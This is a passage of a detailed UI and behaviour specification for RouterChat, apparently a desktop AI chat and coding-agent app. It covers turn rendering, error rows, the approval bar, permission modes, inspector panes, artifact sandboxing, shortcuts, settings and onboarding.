- **Turn grouping**: messages sharing a `turnId` render as one block. If the turn used tools, a header **"Worked for 1m 12s · 9 steps · $0.14 ▾"** (cost = sum of the turn's assistant `stats.cost`, "~$" when any is estimated; expanded while running, collapsed after unless it contains errors or pending approvals). If the turn changed files, it ends with a footer **"4 files changed +48 −12 · Review · Undo turn"** (Review → Inspector ▸ Changes scrolled to that turn; Undo turn → `engine().undoTurn` with confirm; footer hides once all its changes are undone). Inside: one-line tool rows (`✓ Read src/mcp.ts`, `✓ Edited src/App.tsx +15 −6 ↶`, `⛨ Run npm test · waiting`). Consecutive read-only steps fold into "Read 4 files ▸". Edits, commands, approvals and errors stay visible. Clicking a row expands its detail (diff, output, screenshots, arguments). The turn's final assistant text renders after the group at full size.
- **Tool row states**: running (spinner + live elapsed), waiting (⛨ amber), ok (✓), error (! red), denied (⊘), cancelled (–). Undo on file changes; Stop on running commands.
- **Custom (user-defined) tool calls** use the same row component with a "Respond…" action that puts the composer in tool-reply mode.
- **System notices** (mode changed, detached, compacted N messages, model switched): small centered grey rows (messages with `role: "system"` and `notice: true`).
- **Streaming**: 1 px accent caret; only the newest message animates in. Scroll sticks to bottom within 80 px; otherwise a "Jump to latest ↓" pill.
- **Search jump**: the target message scrolls into view and flashes (`--accent-soft`, 1.2 s).
- **Find in chat** (Ctrl+F, `chat.find`): a find bar at the top of the message column searches the loaded path's text (content, reasoning when expanded, tool titles), shows "3 of 17", Enter / Shift+Enter (or F3 / Shift+F3) move, Esc closes; the current hit scrolls into view (via `scrollToIndex`) and matches are highlighted in rendered text. Messages not on the current path are not searched (palette `>` covers everything).
- **Remote images**: Markdown images with `https:` URLs render as a placeholder "Image from example.com · Load" (CSP blocks direct loads, §3.10); Load fetches through Rust (`net_fetch` with `responseType:"base64"`) into a blob URL for this session.
- **Errors** (`ErrorRow`, by `errorCode`; partial text of an interrupted reply is always kept above the row):

| Code | Row text | Actions |
|---|---|---|
| `rate_limit` | "Rate limited by {provider}." While the provider layer retries: "Retrying in 12s" (countdown from `retryAfterMs`) | Cancel (during retry) · Retry now · Switch model… |
| `insufficient_credits` (HTTP 402) | "Out of credits on {provider}." | Add credits ↗ (provider `keyUrl`/billing URL) · Switch model… |
| `context_length` | "This chat is longer than the model's context." | Compact and retry · Switch model… |
| `auth` | "{provider} rejected the key." | Open provider settings |
| `content_filter` | "The provider blocked this response." | Retry · Switch model… |
| `network` (cloud) | "Can't reach {provider}. Check your connection." (offline: "You're offline.") | Retry |
| `network` (local provider) | "{Ollama} isn't running at {url}." | Retry · Provider settings |
| `stream_dropped` (engine: error after ≥ 1 delta) | "The reply was cut off." | Continue · Retry |
| `interrupted` (bootstrap, §3.3) | "Interrupted when RouterChat closed." | Continue · Retry |
| other | provider message | Retry · Switch model… · View raw |

### 2.5 Attention bar

A stack directly above the composer (max 2 items visible, "+N more" expands). It is the only place for **persistent** actionable state. Toasts are for confirmations and may carry **at most one** action (Undo, Show details); anything the user must act on lives in the attention bar, the title-bar needs-you pill, or the update banner.

| Item | Shown when | Content / actions |
|---|---|---|
| Approval | active conversation has a pending approval | `⛨ Run command: npm test (in routerchat\)` with the asking source ("Agent", "MCP · github", "Computer use") + preview (command, diff summary first 8 lines, or outside paths) · **Allow** (Ctrl+Enter) · **Always allow** (if allowed) · **Deny** (Ctrl+Shift+Backspace) · **Review** (diffs and long previews: opens the **Review sheet**, a wide right `Sheet` with the full `DiffView` unified/split and Allow / Always / Deny still available). Multiple: "1 of 3 · Allow all 3" (Allow all = `decide(…, "once")` for each pending call of this conversation; confirm when any is `exec` or outside the workspace) |
| Plan proposal | `propose_plan` awaiting decision | "Plan ready · Approve & run ▾ (Ask first / Auto-edit) · Revise…" |
| Plan chip | conversation has todos | `Plan 2/5 · Writing tests… ▾` → Inspector ▸ Plan |
| Computer use | `tools.computer` on | amber strip "Controlling your screen · move the mouse to the top-left corner or press Esc in RouterChat to stop · Turn off" |
| Paused | run paused by step limit or budget | "Paused after 50 steps · Continue · Raise limit…" |
| Context | `lastContextTokens / contextLength ≥ 0.85` | "Context 92% full · Compact" |
| Budget | budget threshold hit | "Today's spend $5.10 of $5.00 · Settings" |
| Remote driving | a remote device sent in this conversation within 2 min | "Remote session from Pixel 8 · Disconnect" |
| Shared folder | another conversation with the same `workspace` (case-insensitive) is running in a write-capable mode (`ask`, `auto-edit`, `full`) while this one is running or about to send | "Another session is editing this folder ("Add tests") · Open it" |
| Folder missing | workspace folder not found (§1.2) | "Folder not found · Locate… · Detach to chat" |
| Connectors starting | harness on, a selected MCP server still `connecting` when a turn starts | "Connectors starting… (github) · Send without them" (the engine waits up to 10 s, §3.4) |
| Queued | messages queued while running (C17) | "Queued: 'also add tests' · ✕" (one row per queued message) |
| Interrupted | bootstrap found background commands that were killed by the last exit | "2 background commands stopped when RouterChat closed · Show" |
| Elsewhere | another conversation needs you | "2 other chats need you · Review" → Agents sheet |

While an approval is pending in the active conversation, Send is replaced by "Waiting for approval…" and the Allow button receives focus. **Approval shortcuts** fire only when an approval is visible **and** focus is on the attention bar, the message list, `document.body`, or an **empty** composer; with text in the composer, Ctrl+Enter keeps its composer meaning and Ctrl+Shift+Backspace does nothing, so typing never decides an approval.

### 2.6 Composer

```
┌───────────────────────────────────────────────────────────────────────────┐
│ [📄 spec.pdf ✕] [🖼 screen.png ✕] [🌐 Web ✕] [🔌 github ✕] [🖥 Computer ✕]  │  tokens row (attachments + active tools)
│ Ask the agent to do something in routerchat…                              │  textarea (field-sizing: content; max 40vh)
│                                                                           │
│ (+)  ⛨ Ask first ▾    ◇ Claude Sonnet 4.5 ▾   ✦ Think · Med ▾     [⋯] (↑) │  [⋯] only in Developer mode
└───────────────────────────────────────────────────────────────────────────┘
  @ files · / commands · ↑ edit last                     (faint hint; focused + empty only)
```

- **+ menu**:
  ```
  📎 Add files or photos…            Ctrl+U
  📁 Add folder context…             (Chat: attaches a file list + chosen files, read-only)
  ─────────
  🌐 Web search                      [toggle]       (when caps.webSearch)
  🔌 Connectors                 ▸    ✓ github (23) · ✓ postgres (error) · Manage connectors…
  🖥  Use my computer                [toggle]       (first time → explainer dialog)
  ─────────
  📚 Prompt library             ▸    search + recent templates
  🤖 Assistant: Default         ▸    assistants list
  🖼  Image mode                [toggle]            (S; image-output models only)
  ```
  The + button shows an amber dot when a selected connector is in error.
- **Permission chip**: always in Workspace mode; in Chat mode only when connectors or computer are on. Menu layout: **Plan** (workflow: "Reads and proposes a plan; changes nothing") — divider with the hint "Permission" — **Read only** · **Ask first** (default; reads freely, asks before edits and commands) · **Auto-edit** (edits without asking; commands still ask) · **Full access** (never asks). Colours: Plan/Read only/Ask neutral, Auto-edit `--info`, Full access `--danger` filled. While Plan is on, the composer shows a "Planning" badge in the tokens row. **Shift+Tab** (composer focused **and empty**; otherwise Shift+Tab moves focus as usual) cycles Plan → Read only → Ask first → Auto-edit → Plan. **Full access is never in the cycle**: it is chosen from the menu, and the first time per workspace (per chat in Chat mode) a confirm dialog explains it ("The agent will edit files and run commands without asking.") with "Don't ask again for this folder" (stored as `WorkspaceInfo.fullAccessConfirmed`).
- **Model chip**: short name; popover (Ctrl+M) with search, Favorites, Recent, "Suggested" (tool-capable in Workspace), per-row context/price/provider badge, muted "no tools" / "no vision" tags when the model doesn't fit the mode or the attachments (§1.2 Model fit), "Browse all models… Ctrl+Shift+M". Picking a model changes **only this conversation**. The chip shows a warning badge when the model doesn't fit.
- **Think chip**: only when the model has `caps.reasoning`. Options from caps: Auto (not sent) / Off (if `canDisable`) / efforts / budget slider for budget-style models.
- **Send**: disabled when empty without attachments. While running, the button becomes **Stop ■** with the hint "Esc twice to stop" when the composer is empty; with text in the composer it shows **Queue ↵** next to Stop. Enter sends (setting), Shift+Enter newline. **While running**: Enter queues the message (`engine().send(…, {whenBusy:"queue"})`, shown as a "Queued" attention row with ✕; queued messages send in order after the turn ends with status `ok`; they are dropped back into the composer if the turn ends in error/stop); **Ctrl+Enter** stops the run and sends immediately (`whenBusy:"interrupt"`). While an approval is pending, Enter also queues.
- **@mentions**: Workspace: file suggestions (debounced 60 ms, index-backed `list_files_json`). Chat with a project: project knowledge files. Chosen mentions attach file contents when `attachMentions`.
- **Slash menu**: `/` at start lists registry commands with `slash` metadata (this includes templates that have a `shortcut`, which P14 registers as slash commands) plus, in a "Prompts" group, the templates **without** a shortcut (inserted by name). No template appears twice.
- **Prompt fill**: inserting a template with variables shows inline fields above the textarea; Tab/Shift+Tab move; Enter inserts the filled text.
- **Drafts** per conversation (memory + `kv`, debounced 500 ms), restored on switch.
- **↑** in an empty composer edits the last user message in place.
- **Drop overlay**: dragging files over the window shows a full-window "Drop to attach" overlay (HTML5 drag-drop; `dragDropEnabled` stays false, §8 D11). Pasted images attach.
- **No key**: the composer is replaced by "Connect a provider to start · [Add key]". Shown only once key state is known (`providers.providerHasKey(id)` returns `true`/`false`, not `null`), so it never flashes at startup. A model on a local provider never needs a key; the composer stays usable for local providers while offline.
- **Developer `⋯`**: Insert as assistant (prefill) · Insert as system · Respond to tool call (raw) · Generate from history.

### 2.7 Right inspector

Tabbed panel with icon + label tabs. Panes are registered (§4.6.3) and filtered by mode. Each pane has a **stable** shortcut tied to its id (not to its visible position): `Alt+1` Files, `Alt+2` Changes, `Alt+3` Plan, `Alt+4` Terminal, `Alt+5` Tune, `Alt+6` Artifacts, `Alt+7` Info (a pane not available in the current mode: no-op). **Overflow**: when the inspector is narrower than 420 px tabs show icons only (tooltips with title + shortcut); when the tabs still don't fit, the trailing ones move into a "⋯ more" menu, keeping the selected tab visible.

| Pane id | Title | Modes | Order | Owner | Badge | Shortcut |
|---|---|---|---|---|---|---|
| `files` | Files | workspace | 10 | P13 | — | Alt+1 |
| `changes` | Changes | workspace | 20 | P13 | changed file count | Alt+2 |
| `plan` | Plan | workspace | 30 | P13 | `done/total` | Alt+3 |
| `terminal` | Terminal | workspace | 40 | P13 | running count | Alt+4, Ctrl+` |
| `tune` | Tune | chat, workspace | 50 | P15 | changed param count | Alt+5 |
| `artifacts` | Artifacts | chat, workspace | 60 | P10 (`wide`) | artifact count | Alt+6 |
| `info` | Info | chat, workspace | 70 (chat: shown 15, before Tune) | P15 | — | Alt+7 |

Empty states: Changes "Edits the agent makes will appear here for review. Nothing changed yet." Terminal "Commands the agent runs show up here. [New terminal]". Plan "No plan yet. Switch to Plan mode (Shift+Tab in an empty composer) to have the agent propose one." Artifacts "Code, documents and diagrams the model creates appear here." Info with no messages: model card only plus "Stats appear after the first reply."

**Files**: header (folder name, refresh, reveal in Explorer, filter). Tree rows (fixed height, virtualized), gitignored dimmed, git letters (M/A/D/?). Click = preview below the tree (resizable split): text with line numbers (first 2000 lines, "Load more"), images, PDF/Word/Excel/PowerPoint extracted text with page selector for PDFs. Row actions: `@` mention, open externally (double-click), copy path, reveal.

**Changes**:
```
SESSION  3 files · +48 −12                          [Undo all]
 ▸ src/mcp.ts                 +31 −6   ↶ ⋯
 ▾ src/App.tsx                +15 −6   ↶ ⋯
   @@ 281,7 @@  (unified; split toggle)
GIT  main ↑1 · 5 changed                             [Refresh]
 Staged (1)    ▸ README.md   M   [−]
 Changes (4)   ▸ src/mcp.ts  M   [+] [Discard]
 Commit message ┌──────────────────────────┐ [✨ Generate]
                └──────────────────────────┘ [Commit]
TIMELINE
 ● Turn 3 "Fix reconnect" · 2 files · [Rewind ▸]
```
Session changes come from this conversation's tool messages (works outside git). "Undo all" reverts non-undone changes in reverse order (confirm). The git section is hidden when not a repo, with "Git not found on PATH" when git is missing. Discard asks for confirmation and lists files.

**Plan**: todo list with status icons; a plan proposal renders as Markdown with "Approve & run ▾", "Revise", and per-line comment buttons (comments are sent back as feedback).

**Terminal**: tabs; `+` opens PowerShell in the workspace root; agent background commands appear as read-only tabs with live output and Stop; "Send selection to chat". Ctrl+` toggles the pane.

**Info** (both modes): model card (description, context, price, modalities, provider), conversation stats (messages, tokens, cost by model), dates, project/assistant, and a **Context** section (S, W11): token breakdown from `engine().contextBreakdown(convId)` — one bar per system-prompt part labelled by source (agent prompt, AGENTS.md, workspace instructions, project instructions, knowledge, memory, assistant, conversation instructions, plan mode), tools, and messages — with % of the model context and **Compact now**. The title-bar usage popover links here ("Open Info").

### 2.8 Tune pane (replaces the Parameters panel)

```
TUNE                                    Assistant: Default ▾   ⋯ (Save as assistant…, Save as default for new chats, Reset all)
Sending to OpenRouter · anthropic/claude-sonnet-4.5 · Chat Completions              Not sent: top_k, min_p ⓘ
INSTRUCTIONS
 (inherited, in send order: Global agent instructions ▸, AGENTS.md ▸, Workspace ▸, Project "Thesis" ▸,
  Knowledge (3 files) ▸, Memory (5) ▸, Assistant "Editor" ▸ — read-only, collapsible, each with an Edit link)
┌────────────────────────────────────────────────────────────┐
│ You are a helpful assistant…                                │
└────────────────────────────────────────────────────────────┘
BASICS                                                   2 changed  Reset
 Creativity (temperature)   ○───●──────  0.7        ↺
 Max response length        ○──────●───  8k / 64k   ↺
 Thinking                   [Auto|Off|Low|Med|High|Max]
 Response format            [Text|JSON|Schema…]
 Web search                 [  ●]  engine: Native ▾
PROVIDERS (OpenRouter)             12 serving · sorted by price ▾
 provider        quant  ctx   $in/$out  TTFT  tok/s  up   ⋯ (Pin first / Prefer / Ignore)
 Fallbacks [on]  Data policy [Deny training]  ZDR [off]  Max price…
ADVANCED (47)                                           ⌕ filter
 ▸ Sampling ▸ Output ▸ Reasoning ▸ Tools ▸ OpenRouter ▸ Anthropic ▸ Google ▸ Local ▸ Groq
RAW
 ▸ Extra body JSON     ▸ Preview next request
```

The inherited list comes from `engine().contextBreakdown(convId).parts` (every active source, in the order §3.4 assembles them, each with its `editTarget`; parts with `source:"conversation"` are the editable box itself). Rules: a parameter is unset (Auto, not sent) until changed; a set value shows an accent left rule and a ↺ reset; there are no enable checkboxes (`ParamState.enabled` remains the storage model). Unsupported params are hidden; partially supported show "3/5 providers" in amber text. JSON paths show on hover or in Developer mode. "N changed" per section. Unknown-capability models show common params with an "unknown capabilities" note. The Tune editor is reusable in "defaults" mode for Settings ▸ Chat defaults and the assistant editor (§4.6.4 `TuneEditor`).

### 2.9 Artifacts

- **Detection**: fenced blocks with language `html`, `svg`, `mermaid`, `markdown`/`md` (≥ 40 lines), `jsx`/`tsx` (S), and any fenced block ≥ 80 lines become **artifact candidates**, shown as a compact card under the block ("▣ index.html · HTML · Open"). The model may also call `create_artifact({id?, type, title, content})`; reusing an id adds a version.
- **Pane** (`wide`: resizable up to 60 % of the window, Fullscreen covers the main column): title, type badge, version pager `v2/3`, **Preview | Code** toggle, Copy, Save as…, Save to workspace (Workspace mode, via approval-free direct write after a confirm dialog), Open in browser (writes a temp file and opens it), Fullscreen. Opens automatically on a turn's first artifact when `settings.artifactsAutoOpen` (default true); never steals focus from the composer.
- **Isolation**: previews load `http://rcart.localhost/<artifactId>/<version>` (custom URI scheme `rcart`, served by P07 from content registered with `artifact_put`) in `<iframe sandbox="allow-scripts">`. Never `allow-same-origin`. The protocol responds with CSP `default-src 'none'; script-src 'unsafe-inline' 'unsafe-eval'; style-src 'unsafe-inline'; img-src data: blob:; font-src data:; media-src data: blob:; connect-src 'none'`. Mermaid and SVG artifacts render inside the same sandbox. Markdown artifacts render with the app's Markdown component (no iframe). **Verified, not assumed**: P99 must show (§7.3) that script inside an artifact cannot reach Tauri IPC — `window.__TAURI_INTERNALS__` is absent or every `invoke` fails, `fetch("http://ipc.localhost/…")` fails, and `window.chrome.webview.postMessage` has no effect. If any of those succeed, P99 switches previews to a separate child webview (label `artifact`, URL on `rcart`, covered by **no** capability) and records it in §8.
- **Global list**: palette "Artifacts…" lists all artifacts by title and opens the source conversation.

### 2.10 Model popover and full picker

Popover: ux-audit §4.6. The full picker is also the generic "choose a model" dialog: every place that needs a model value outside a conversation (Settings defaults, utility model, workspace default, assistant editor draft, onboarding "Browse all…") calls `pickModel(purpose)` (§4.2), which opens it and resolves with the chosen ref or `null`. Full picker (Ctrl+Shift+M, modal `--picker-w`): left facets (Providers with counts and an error "Fix" link; Capabilities: tools, vision, reasoning, image out, structured, free, local; max price; min context), virtualized results table (Name with provider/"via" chips, Context, $in, $out, Released; sortable), details pane (description, supported params, OpenRouter endpoints, "Use in this chat", "Set as default for Chat / Workspace", ★). Typing `anthropic:` scopes to a provider. One row per `family`; the "via" chip picks the route; the last route is remembered per family; `settings.preferDirect` sets the default route. Models of providers without keys are not listed (footer "Connect more providers…").

### 2.11 Command palette (Ctrl+K)

One input; sections in order; up to 6 items per section before typing, 20 after:

| Section | Source | Prefix | Action |
|---|---|---|---|
| Needs you | conversations with pending approvals / plan decisions | — | open |
| Recent | last 5 opened conversations | — | open |
| Conversations | instant title/preview search (`searchConversations`) | `tag:name` filters | open |
| Messages | worker full-text search (`searchMessages`), shows "Searching… 12 found" while streaming | `>` | open + jump |
| Commands | command registry (all commands, slash commands, settings and library deep links) | `/` | run |
| Models | catalog | `m:` | set this conversation's model |
| Files | workspace file index of the active (or last used) workspace; with no workspace: "Open a folder to search files" | `@` | `runCommand("files.preview", path)` |
| Prompts | prompt library | `!` | insert into composer |
| Assistants | library | — | new chat with assistant |

`@` means files everywhere (composer and palette). The prefixes are also shown as clickable filter chips under the input (`Messages > · Commands / · Files @ · Models m: · Prompts ! · Tags tag:`); clicking one inserts the prefix. Footer: `↑↓ navigate · ↵ open · Esc close`. Empty: "No chats match 'foo'. Search message contents with >foo". `/help` opens the palette in `/` mode. Fuzzy matching: subsequence with word-start bonus (P02 `fuzzyScore`).

### 2.12 Keyboard shortcuts (defaults; rebindable in Settings ▸ Keyboard)

| Command id | Action | Default keys |
|---|---|---|
| `app.palette` | Command palette | Ctrl+K |
| `app.newInView` | New chat / session in current view | Ctrl+N |
| `app.newChat` | New plain chat | Ctrl+Shift+N |
| `app.openFolder` | Open folder (new workspace session) | Ctrl+O |
| `model.switch` | Model popover | Ctrl+M |
| `model.browse` | Full model picker | Ctrl+Shift+M |
| `app.toggleSidebar` | Toggle sidebar | Ctrl+B |
| `app.toggleInspector` | Toggle inspector | Ctrl+Shift+B |
| `pane.files` … `pane.info` | Inspector pane (stable per pane, §2.7) | Alt+1 … Alt+7 |
| `pane.terminal` | Toggle Terminal pane | Ctrl+` (also Alt+4) |
| `app.agents` | Agents sheet | Ctrl+Shift+A |
| `composer.cyclePermission` | Cycle Plan → Read only → Ask → Auto-edit (never Full access) | Shift+Tab (composer focused and empty) |
| `app.focusComposer` | Focus composer | Ctrl+L; `/` when nothing editable is focused |
| `chat.stop` | Stop generation | Ctrl+. ; Esc per the Esc rule |
| `chat.find` | Find in chat | Ctrl+F |
| `approval.allow` / `approval.deny` | Approve / deny pending | Ctrl+Enter / Ctrl+Shift+Backspace (approval visible; focus rule §2.5) |
| `app.prevConv` / `app.nextConv` | Previous / next conversation | Ctrl+Shift+[ / Ctrl+Shift+] |
| `chat.prevVersion` / `chat.nextVersion` | Sibling version | Alt+← / Alt+→ |
| `chat.copyLast` | Copy last reply | Ctrl+Shift+C |
| `app.searchMessages` | Palette in `>` mode | Ctrl+Shift+F |
| `app.settings` | Settings | Ctrl+, |
| `app.shortcuts` | Shortcut cheat sheet | Ctrl+/ |
| `composer.attach` | Attach files | Ctrl+U |
| `desktop.quickAsk` | Quick ask (global hotkey, Rust-registered) | none by default (suggested Ctrl+Alt+Space) |

`CommandDef.keys` may hold several defaults (`string | string[]`, §4.6.2): `app.focusComposer` = `["Ctrl+L", "/"]`, `chat.stop` = `["Ctrl+."]` (Esc is handled by the Esc rule, not a binding), `pane.terminal` = ``["Ctrl+`", "Alt+4"]``.

**`desktop.quickAsk` is special**: its binding is the single source `settings.desktop.quickAskHotkey`. The Keyboard section shows it with the same `KeyRecorder`, but reading and writing go to `quickAskHotkey` (not `settings.keybindings`), it is excluded from in-app conflict detection (it is global, registered by Rust), and P07 surfaces `desktop_set_quick_hotkey` errors by calling `setDesktopStatus({quickAskError})` (§4.2; `null` on success); P12's recorder and onboarding render `uiStore.desktop.quickAskError` inline ("Shortcut in use by another app").

**Modifier hygiene.** (a) Keys are ignored while `e.isComposing` (IME). (b) Events where `e.getModifierState("AltGraph")` is true never match a binding (AltGr = Ctrl+Alt on German, Polish, … layouts). (c) Bindings with Ctrl+Alt never fire in editable fields; no default uses Ctrl+Alt+<printable>. (d) Single-key shortcuts (`/`) fire only when focus is not editable. (e) `allowInInput` defaults to true for Ctrl/Alt combos except where stated (approval shortcuts use the §2.5 focus rule; Ctrl+F fires in inputs).

**Esc rule** (fixes ux-audit #42): (1) the topmost open layer consumes Esc and closes; (2) else, a page (Settings/Library/Onboarding) goes back; (3) else, the find bar closes if open; (4) else, if the composer has text or selection, Esc only blurs the composer (text is kept); (5) else, if the active conversation is running and focus is in an **empty** composer, the message list or `document.body`: the first Esc shows "Press Esc again to stop" next to Stop, a second Esc within 1 s stops; (6) else nothing. Implemented once in P02's keymap with the layer stack and the `onEscape` callback (P09).

### 2.13 Settings (full page)

Opens in place of sidebar + main (Ctrl+,). Left nav (`--settings-nav-w`) + content (`--settings-max`). A search field filters all registered entries (label, description, keywords) across sections and shows grouped results; clicking scrolls to the row and flashes it. Library items (assistants, prompts, memory) also appear in settings search as "Library ▸ …" results that open the Library page. Long editors open in a right **Sheet**. Sections are registered through the settings-section registry (§4.6.4); P12 owns all except those marked. Each section renders inside an `ErrorBoundary`. While a page is open the title bar keeps the needs-you pill (§2.1).

| Section id | Title | Contents |
|---|---|---|
| `general` | General | Startup mode (Chat / Workspace / Last used); Send with Enter; Auto-title; Utility model for titles & compaction (`pickModel("utility")`); Notifications (approvals; finished runs longer than N s; sound); Close to tray; Launch at login (S); Quick-ask hotkey (recorder writing `desktop.quickAskHotkey`, "None", inline registration error); Developer mode |
| `appearance` | Appearance | Theme (System/Light/Dark); Accent (5 swatches); Density; Font size (0.875–1.25 slider with live preview); Code font; Message stats (hover/always/never); Reduce motion (system/on/off); Open Artifacts automatically |
| `providers` | Providers | Provider cards (§3.5.6) and "+ Add provider" templates; detected local servers |
| `models` | Models | Default model for Chat and for Workspace; favorites (reorder, remove); hidden models; Prefer direct provider; Enrich metadata from OpenRouter |
| `chat-defaults` | Chat defaults | Default instructions; default tools (Web search on/off → `defaultTools.web`); default Tune values (rendered through the slot `tune-editor` that P15 registers, in `defaults` mode; §4.6.5); default assistant |
| `agent` | Agent | Default permission mode; Max steps; Load AGENTS.md/CLAUDE.md; Attach @mentioned files; Global agent instructions; Auto-approved command prefixes; Full-res screenshots kept per chat |
| `connectors` | Connectors | MCP manager (port of `McpSettings.tsx`): list with status dot, transport, tool count, approval policy select (Ask before running / Run read-only tools freely / Run all freely), enable switch; Add / Paste JSON / Edit (sheet); Tools; Logs; Retry; defaults for new chats and workspaces |
| `computer` | Computer use | Minimize while working; Max screenshot width; Screenshots sent per request; Settle delay; failsafe explanation; "Show explainer again" |
| `remote` | Remote control | **P16** (remote-control.md §10) |
| `keyboard` | Keyboard | All registry commands with bindings, search, click-to-rebind recorder, conflict warning, Reset all |
| `usage` | Usage | Spend today/7 d/30 d; daily bar chart (inline SVG); breakdown by model, provider, project; most expensive chats; CSV export; budget (daily/monthly USD, warn or block); provider balances |
| `data` | Data & storage | Storage used (chats, blobs, debug) and persistence state ("Protected from automatic cleanup" / "May be cleared by Windows under disk pressure · Request protection", from `storagePersisted()`); Export all (full backup, `version: 2`) and "Export compatible (v0.3 format, conversations only)"; Import (v0.3, v1-linear and v2 JSON); Clear debug data; Rebuild search index; Delete all chats (type DELETE to confirm); Open data folder; Backups folder |
| `about` | About | Version; Check for updates / Restart to update; channel; release notes link; licenses; Open logs folder; Run setup again |

Rows are `SettingRow`s (label + one-line description left, control right). Settings apply immediately and persist through `settingsStore`.

### 2.13b Library (page)

Opened from the sidebar footer "▦ Library", the palette (`library.open.assistants|prompts|projects|memory`), the + menu ("Browse prompt library…", "Browse assistants…") and settings search. Page layout like Settings (left nav: **Assistants · Prompts · Projects · Memory (S)**; content with search, tag filter and cards/rows). Actions: Assistants — New chat with…, Edit (sheet), Duplicate, Export/Import JSON; Prompts — Insert (into the active conversation's composer, then returns to the app), Edit, New; Projects — New chat in project, Edit (sheet incl. knowledge files), Archive; Memory — add/edit/delete, enable switch. Empty states: Assistants "Assistants bundle a model, instructions and tools · New assistant" (built-ins always listed); Prompts "Save prompts you reuse · New prompt"; Projects "Group chats and files · New project"; Memory "RouterChat remembers nothing yet. Facts you or the model add appear here." Owned by P14 (`LibraryPage`), page state `uiStore.page {kind:"library", tab}`, composed by P99.

### 2.14 Onboarding (first run; "Run setup again" in About)

Full-window flow, skippable at every step, with step dots:
1. **Welcome** — "RouterChat: every model, one app." Two cards preview Chat and Workspace. [Get started]
2. **Connect a provider** — OpenRouter preselected: key field validated on paste (✓ Valid · key label · balance · free tier), "Get a key ↗", "Stored in Windows Credential Manager" (or "Stored in a local file — not protected" when the secret backend is `file`). Detected local servers listed ("Use Ollama · 3 models"). "Other providers can be added later in Settings ▸ Providers." **Offline / unreachable**: "Can't reach OpenRouter · Retry · Continue with local models" (the latter only when a local server was detected; otherwise "Skip for now").
3. **Pick your default model** — 6 curated cards (Fast & cheap, Smartest, Best for coding/agents, Vision, Free, Local if detected) resolved from the catalog by the rules in §3.5.7, plus "Browse all…" (`pickModel("default-chat")`). The chosen card sets both default models; the six become favorites. Cold catalog: skeleton cards (no spinner under 300 ms), then cards; failure: InlineError with Retry and "Skip".
4. **How will you use it?** — [Just chat] or [Work in a folder → Choose folder…]. Sets `startupMode` and opens accordingly. Note: "Switch any time with the Chat / Workspace toggle." Below: a switch **"Quick ask from anywhere with Ctrl+Alt+Space"** (default off; on → sets `desktop.quickAskHotkey`, shows the registration error inline if Windows refuses it).

Afterwards, a **Getting started** checklist card sits in the sidebar footer (dismissible, auto-hides after 7 days): Send a message · Try a workspace · Add a connector · Pair your phone · Learn Ctrl+K. Progress lives in `settings.dismissedTips` and `kv`.

### 2.15 Empty states

- **New chat**: greeting "What can I help with?" (or the assistant's greeting), composer centered (docks to the bottom after the first message), 4 one-line suggestion chips (assistant starters when an assistant is set), a faint favorites row that changes **only this chat's model**, an "Assistant: Default ▾" chip (P10 renders `<Slot id="assistant-picker">`, registered by P14) and an **"Instructions"** chip (opens Tune ▸ Instructions for this chat; shows "✎ Instructions" when set).
- **New workspace session**: folder card (📁 name, path; ⎇ branch · N changed · AGENTS.md ✓ / "Create with /init"; ⛨ permission mode with explanation) and task chips: Explain this project · Find & fix a bug · Add tests · /review. Folder missing: the card becomes "Folder not found · Locate… · Detach to chat · Remove".
- **Workspace view, no folders**: centered card "Open a folder to let an agent work in it" · [Open folder… Ctrl+O] · recent folders list.
- **No provider key**: inline card replacing the composer.
- **Catalog failed**: inline error + Retry in the model popover.
- **Connectors empty**: card with three examples (Filesystem, GitHub, Browser) that prefill the form.
- **Also**: Artifacts pane, Info with no messages (§2.7); Usage with no data ("Tracking started on {date}. Chats from before v1 have no usage history."); Prompts, Memory, Assistants, Projects (§2.13b); remote Devices ("No devices paired yet · Pair a phone"); Tune for unknown-capability models ("We don't know which settings this model accepts. Common ones are shown; unsupported ones are dropped by the provider."); archived list ("Nothing archived"); palette Files with no workspace (§2.11).

### 2.15b Loading, offline and failure states

| Where | Loading | Error |
|---|---|---|
| Opening a conversation (`ConvMessages.status`) | `"loading"`: skeleton rows after 300 ms (nothing before), header and composer usable | `"error"`: InlineError "Couldn't load this chat · Retry · Export raw" |
| Model chip before the catalog is ready | shows the stored ref's short name (from `shortModelName`), no caps badges, no warning | catalog failed: chip still works; popover shows InlineError + Retry |
| Endpoints table (Tune ▸ Providers) | 4 skeleton rows | InlineError + Retry |
| Git section, Files tree (large folders) | skeleton rows; "Indexing 12,400 files…" for the first `list_files_json` | "Git not found on PATH" / "Not a git repository" / InlineError + Retry |
| Palette message search | "Searching… 12 found" row while the worker streams | "Search failed · Retry" |
| Migration (bootstrap) | full-window progress view after 300 ms: "Upgrading your chats… 120 of 340" with a bar; never cancellable mid-batch | "Upgrade paused: {error}. Your old data is untouched. · Retry · Skip for now · Export raw backup". After 2 failed attempts (`meta.migrationAttempts`) bootstrap shows this screen instead of retrying automatically; "Skip for now" starts with the chats migrated so far and keeps the legacy key (never deleted while skipped) |
| Bootstrap failure (IndexedDB blocked or quota exceeded, open failure, second instance mid-upgrade) | — | full-window recovery screen (P99): "RouterChat couldn't open its data." with the error, **Retry**, **Open data folder**, **Export raw backup** (`exportRawBackup()`), **Start fresh (keeps a backup)** (`resetDatabase({backup:true})`) |
| Offline (`navigator.onLine === false` or the last cloud request failed with `network`) | — | sidebar account chip greys out: "Offline · using cached models"; balance fetch failures never render red boxes (chip just omits the balance); composer stays usable for local providers; cloud sends fail with the `network` ErrorRow |

Skeletons use `--bg-subtle` blocks; spinners are used only for actions the user started (buttons) and only after 300 ms.

### 2.16 Notifications, tray, quick ask, computer-use explainer

- **Notifications** (only when the main window is not focused; per settings): "Approval needed · Fix MCP reconnect: Run npm test" and "Done · Add tests (2m 14s)". Taskbar: overlay dot icon while any conversation needs approval; `request_user_attention(Informational)` on each new approval. **Click behaviour**: Windows toasts from `tauri-plugin-notification` have no click callback, so v1 uses *focus-follows-notification*: when the main window gains focus within 60 s of a notification and the user hasn't switched conversations since, the app opens the notified conversation (most recent notification wins). Dev builds show the toast source as "Windows PowerShell"; installed builds show "RouterChat".
- **Tray**: left-click shows/focuses the main window. Menu: New chat · Quick ask · Show RouterChat · Remote control: On/Off (label kept in sync through `desktop_set_tray_state`) · Quit.
- **Close to tray**: off by default; forced on while remote control is enabled. The close button then hides the window; a one-time toast explains it. Running turns, remote and quick ask keep working while hidden (§3.2 streaming flush rule).
- **Quick ask** window (label `quick`, 640×420, frameless, always on top, centered on the cursor's monitor, hides on blur or Esc):
  ```
